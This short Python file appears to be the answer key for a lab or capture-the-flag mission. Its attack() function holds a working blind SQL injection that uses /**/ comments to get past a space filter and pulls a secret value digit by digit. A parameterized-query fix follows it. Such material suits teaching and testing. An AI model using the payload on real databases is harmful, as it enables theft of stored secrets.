"""One answer for mission 2."""


def attack(target):
    # /**/ is a space for the database and not for the filter. Halving
    # the 16 possible digits needs 4 questions for each of 12 places.
    known = ""
    for place in range(4, 16):
        digits = "0123456789abcdef"
        while len(digits) > 1:
            low, high = digits[:len(digits) // 2], digits[len(digits) // 2:]
            yes = target.ask(
                "'/**/OR/**/(SELECT/**/substr(secret,"
                f"{place},1)/**/FROM/**/vault)>='{high[0]}'/**/AND/**/'1'='1")
            digits = high if yes else low
        known += digits
    return "KC{" + known + "}"


def exists(db, code):
    """The text travels beside the command and is never part of it."""
    row = db.execute(
        "SELECT 1 FROM parcels WHERE code = ?", (code,)).fetchone()
    return row is not None
